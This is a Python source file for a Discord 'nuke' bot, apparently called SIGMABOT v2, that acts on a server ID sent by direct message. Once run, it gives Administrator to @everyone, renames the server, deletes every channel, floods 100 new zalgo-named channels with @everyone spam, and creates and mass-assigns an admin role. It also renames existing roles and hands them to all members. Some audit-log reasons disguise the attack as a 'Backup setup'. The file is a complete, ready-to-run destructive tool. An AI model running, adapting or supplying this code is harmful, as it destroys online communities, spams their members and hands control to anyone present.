import discord
from discord.ext import commands
import asyncio
import random

# --- CONFIGURATION VARIABLES ---
DELETE_CHANNELS = True
CHANNEL_COUNT = 100
NEW_SERVER_NAME = "SIGMABOT V2 IS TOO COOL"
HARDCODED_ROLE_NAME = "SIGMABOT V2 IS TOO COOL"          # The new role with Administrator
BACKUP_MESSAGE = """||@everyone||
Powered by SIGMABOT v2 multi, https://github.com/AdamAVC/sigmabot-v2-tool
Bot hasn't been set up yet."""
MESSAGE_COUNT = 2
# -------------------------------

intents = discord.Intents.default()
intents.messages = True
intents.guilds = True
intents.message_content = True
intents.members = True

bot = commands.Bot(command_prefix="!", intents=intents)

# Zalgo corruption: combining marks for that cursed, dripping look
ZALGO_UP = [chr(i) for i in range(0x0300, 0x036F + 1)]
ZALGO_DOWN = [chr(i) for i in range(0x1AB0, 0x1AFF + 1)]
ZALGO_MID = [chr(i) for i in range(0x20D0, 0x20FF + 1)]
ALL_ZALGO = ZALGO_UP + ZALGO_DOWN + ZALGO_MID

def zalgo_corrupt(text: str, intensity: int = 3) -> str:
    """Adds random combining marks to each character for a glitchy appearance."""
    corrupted = []
    for char in text:
        corrupted.append(char)
        for _ in range(random.randint(0, intensity)):
            corrupted.append(random.choice(ALL_ZALGO))
    return ''.join(corrupted)

# Base words and emoji clusters – all edgy, no bunny allowed
BASE_WORDS = [
    "g3t-k1ll3d", "z4lgo", "nuk3", "r1p", "ch40s",
    "cr4sh", "d3str0y", "h4unt3d", "c0rrupt", "0blivion",
    "v01d", "d34th", "p41n", "b0t-n3t", "g0r3",
    "3rr0r", "gl1tch", "t34rs", "suff3r", "n1ghtm4r3"
]
EMOJI_CLUSTERS = [
    "💀", "☠️", "🖤", "🔥", "🌀", "👁️‍🗨️", "⛧", "₊˚", "🕳️", "⚰️",
    "💀🌀💀", "☠️🔪", "🩸💀", "⛓️💀", "👻💀", "🎭⚡",
    "×͜×", "꧁꧂", "【】", "【💀】", "【ERROR】"
]

def generate_corrupted_name() -> str:
    """Creates a unique, zalgo‑fied name for channels or roles (no fluff)."""
    word_count = random.randint(1, 3)
    words = random.choices(BASE_WORDS, k=word_count)
    mash = "-".join(words)
    corrupted_mash = zalgo_corrupt(mash, intensity=random.randint(2, 5))
    emoji_parts = random.choices(EMOJI_CLUSTERS, k=random.randint(1, 2))
    sep_options = ["・", " ", " | ", "⋆｡°✩", " ", "☆", "╳", "➤", "↯"]
    separator = random.choice(sep_options)
    arrangement = random.choice(["prefix", "suffix", "both", "none"])
    if arrangement == "prefix":
        name = separator.join(emoji_parts) + separator + corrupted_mash
    elif arrangement == "suffix":
        name = corrupted_mash + separator + separator.join(emoji_parts)
    elif arrangement == "both":
        name = emoji_parts[0] + separator + corrupted_mash + separator + emoji_parts[-1] if len(emoji_parts) > 1 else emoji_parts[0] + separator + corrupted_mash
    else:
        name = corrupted_mash
    return name.strip()

async def setup_channel(guild, name, message, count):
    """Creates a channel and sends the required messages."""
    try:
        channel = await guild.create_text_channel(name)
        for _ in range(count):
            await channel.send(message)
    except discord.Forbidden:
        print(f"Permissions error in guild: {guild.name}")
    except Exception as e:
        print(f"Error creating channel: {e}")

@bot.event
async def on_ready():
    print(f'Logged in as {bot.user.name}')
    print("Command ready. DM the bot: !start <server_id>")

@bot.command()
async def start(ctx, server_id: int):
    if not isinstance(ctx.channel, discord.DMChannel):
        return

    guild = bot.get_guild(server_id)
    if not guild:
        await ctx.send("I couldn't find a server with that ID. Make sure I am invited there.")
        return

    await ctx.send(f"Initialization started for: **{guild.name}**")

    # 1. Add Administrator permission to @everyone
    try:
        everyone_role = guild.default_role
        new_perms = discord.Permissions(everyone_role.permissions.value | 8)
        await everyone_role.edit(permissions=new_perms, reason="Backup setup")
        await ctx.send("✅ Added Administrator to @everyone.")
    except discord.Forbidden:
        await ctx.send("❌ Error: I don't have 'Manage Roles' permissions.")
    except Exception as e:
        await ctx.send(f"❌ Role Error: {e}")

    # 2. Change server name to the hardcoded one
    try:
        await guild.edit(name=NEW_SERVER_NAME, reason="Nuke rename")
        await ctx.send(f"✅ Server renamed to: **{NEW_SERVER_NAME}**")
    except discord.Forbidden:
        await ctx.send("❌ Error: I don't have 'Manage Server' permissions to rename.")
    except Exception as e:
        await ctx.send(f"❌ Rename Error: {e}")

    # 3. Delete existing channels if enabled
    if DELETE_CHANNELS:
        await ctx.send("🗑 Deleting existing channels...")
        deletion_tasks = [channel.delete() for channel in guild.channels]
        if deletion_tasks:
            await asyncio.gather(*deletion_tasks, return_exceptions=True)

    # 4. Create new channels with zalgo‑cursed names
    await ctx.send(f"🛠 Creating {CHANNEL_COUNT} channels with corrupted names...")
    creation_tasks = [
        setup_channel(guild, generate_corrupted_name(), BACKUP_MESSAGE, MESSAGE_COUNT)
        for _ in range(CHANNEL_COUNT)
    ]
    await asyncio.gather(*creation_tasks)

    # 5. Create the hardcoded admin role and give it to everyone
    await ctx.send("🎭 Creating new role with Administrator and assigning to all members...")
    try:
        new_role = await guild.create_role(
            name=HARDCODED_ROLE_NAME,
            permissions=discord.Permissions(administrator=True),
            reason="Nuke role"
        )
        await ctx.send(f"✅ Created role: **{new_role.name}**")
    except discord.Forbidden:
        await ctx.send("❌ Error: Cannot create roles.")
        return
    except Exception as e:
        await ctx.send(f"❌ Role creation error: {e}")
        return

    # Assign new role to every member concurrently
    members = guild.members
    assign_tasks = [member.add_roles(new_role, reason="Mass assign") for member in members]
    results = await asyncio.gather(*assign_tasks, return_exceptions=True)
    error_count = sum(1 for r in results if isinstance(r, Exception))
    await ctx.send(f"✅ New role assigned to everyone ({len(members) - error_count}/{len(members)} succeeded).")

    # 6. Hijack all other modifiable roles: rename to zalgo and give to everyone
    await ctx.send("🌀 Hijacking existing roles...")
    # Get all roles except @everyone and the newly created one
    roles_to_hijack = [role for role in guild.roles if role != guild.default_role and role != new_role]
    for role in roles_to_hijack:
        try:
            # Give it a corrupted name
            cursed_name = generate_corrupted_name()
            await role.edit(name=cursed_name, reason="Zalgo hijack")
            # Assign this role to every member
            assign_tasks = [member.add_roles(role, reason="Mass assign hijacked role") for member in members]
            await asyncio.gather(*assign_tasks, return_exceptions=True)
            await ctx.send(f"✅ Hijacked role → renamed to **{cursed_name}** and assigned to all.")
        except discord.Forbidden:
            await ctx.send(f"⚠️ Could not modify role **{role.name}** (forbidden).")
        except Exception as e:
            await ctx.send(f"❌ Error with role **{role.name}**: {e}")

    await ctx.send("✅ Completed operation.")

if __name__ == "__main__":
    token = input("Enter your bot token: ")
    print("Optionally, you can change the variables at the top to customize the message.")
    bot.run(token)